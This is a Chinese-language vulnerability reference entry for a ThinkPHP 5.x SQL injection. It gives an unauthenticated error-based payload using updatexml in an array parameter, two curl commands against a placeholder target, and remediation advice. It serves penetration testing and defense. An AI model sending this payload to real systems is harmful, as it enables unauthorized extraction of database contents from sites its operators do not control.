---
title: ThinkPHP5 SQL注入漏洞
severity: high
product: thinkphp
versions: "<= 5.x"
ports: 8080
keywords: THINKPHP-IN-SQLINJECTION, sqli, 无需认证, ThinkPHP, ThinkPHP 5.x, thinkphp
entry: 找到存在注入的接口
verified: false
sources: WgpSec AboutSecurity · Vuln/web/thinkphp/THINKPHP-IN-SQLINJECTION.md
---

## 指纹

- ThinkPHP
- ThinkPHP 5.x

## 漏洞描述

ThinkPHP 5.x 版本中存在 SQL 注入漏洞。由于没有正确处理数组类型的请求参数，攻击者可以通过构造恶意的 SQL 语句获取数据库敏感信息。

## 影响版本

- ThinkPHP 5.x

## 前置条件

- 无需认证
- 目标使用 ThinkPHP 5.x 且存在注入点

## 利用步骤

1. 找到存在注入的接口
2. 使用报错注入或布尔注入获取数据

## Payload

```bash
# 利用数组参数进行 SQL 注入
curl "http://target:8080/index.php?ids[0,updatexml(0,concat(0xa,user()),0)]=1"
```

## 验证方法

```bash
# 检查是否返回数据库用户信息
curl -s "http://target:8080/index.php?ids[0,updatexml(0,concat(0xa,user()),0)]=1" | grep user
```

## 修复建议

1. 升级 ThinkPHP 至最新版本
2. 使用参数化查询
3. 对用户输入进行严格过滤

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/thinkphp/THINKPHP-IN-SQLINJECTION.md`
